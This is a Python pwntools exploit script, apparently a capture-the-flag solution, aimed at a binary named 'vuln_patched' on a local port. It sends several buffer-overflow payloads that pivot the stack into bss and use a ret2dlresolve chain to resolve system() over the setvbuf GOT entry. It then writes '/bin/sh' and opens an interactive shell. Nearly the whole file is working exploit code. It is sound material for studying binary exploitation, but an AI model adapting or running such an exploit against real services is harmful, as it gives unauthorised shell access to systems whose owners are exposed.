#!/usr/bin/env python3

import argparse

from pwn import (
    ELF,
    ROP,
    Ret2dlresolvePayload,
    context,
    flat,
    process,
    raw_input,
    remote,
)

parser = argparse.ArgumentParser()
parser.add_argument("-L", action="store_true")
parser.add_argument("-T", "--threads", type=int, default=None, help="thread count")
args = parser.parse_args()


FILE = "./vuln_patched"
HOST, PORT = "localhost", 1337

context(log_level="debug", binary=FILE, terminal="kitty")

elf = context.binary
libc = elf.libc
rop = ROP(elf)


def mangle(pos, ptr, shifted=1):
    if shifted:
        return pos ^ ptr
    return (pos >> 12) ^ ptr


def demangle(pos, ptr, shifted=1):
    if shifted:
        return mangle(pos, ptr)
    return mangle(pos, ptr, 0)


def launch(argv=None, envp=None):
    global target, thread

    if argv is None:
        argv = [FILE]

    if args.L and args.threads is not None:
        raise ValueError("Options -L and -T cannot be used together.")

    if args.L:
        target = process(argv, env=envp)
    elif args.threads:
        if args.threads <= 0:
            raise ValueError("Thread count must be positive.")
        process(FILE)

        thread = [remote(HOST, PORT, ssl=False) for _ in range(args.threads)]
    else:
        target = remote(HOST, PORT, ssl=True)


def main():
    launch()

    target.success(hex(elf.bss()))

    read = elf.sym["vuln"] + 0xC
    payload = flat(
        {
            0x40: elf.sym["stdout"] + 0x40,
            0x48: read,
        },
        filler=b"\x00",
    )
    # raw_input("DEBUG")
    target.sendline(payload)

    dlresolve = Ret2dlresolvePayload(
        elf=elf,
        symbol="system",
        args=[],
        resolution_addr=elf.got["setvbuf"],
        data_addr=0x404070,
    )
    target.hexdump(dlresolve.payload)
    payload = flat(
        {
            0x0: elf.sym["stdout"] + 0x8,
            0x8: b"/bin/sh\x00",
            0x40: elf.bss() + 0xEE0 + 0x40,
            0x48: read,
            0x50: dlresolve.payload,
        },
        filler=b"\x00",
    )
    raw_input("DEBUG")
    target.sendline(payload)

    rop.ret2dlresolve(dlresolve)
    target.success(rop.dump())

    payload = flat(
        {
            0x48: rop.chain(),
            0x58: rop.ret.address,
            0x60: elf.sym["main"],
        },
        filler=b"\x00",
    )
    raw_input("DEBUG")
    target.sendline(payload)

    target.interactive()


if __name__ == "__main__":
    main()
